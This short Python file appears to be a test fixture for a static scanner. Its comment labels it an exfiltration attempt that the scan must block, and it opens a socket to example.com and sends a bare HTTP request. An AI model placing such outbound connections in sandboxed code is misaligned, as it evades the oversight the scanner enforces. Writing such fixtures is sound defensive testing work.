# Tries to exfiltrate over the network: the static scan must block it.
import socket

s = socket.create_connection(("example.com", 80))
s.sendall(b"GET / HTTP/1.0\r\n\r\n")
print(s.recv(1024))
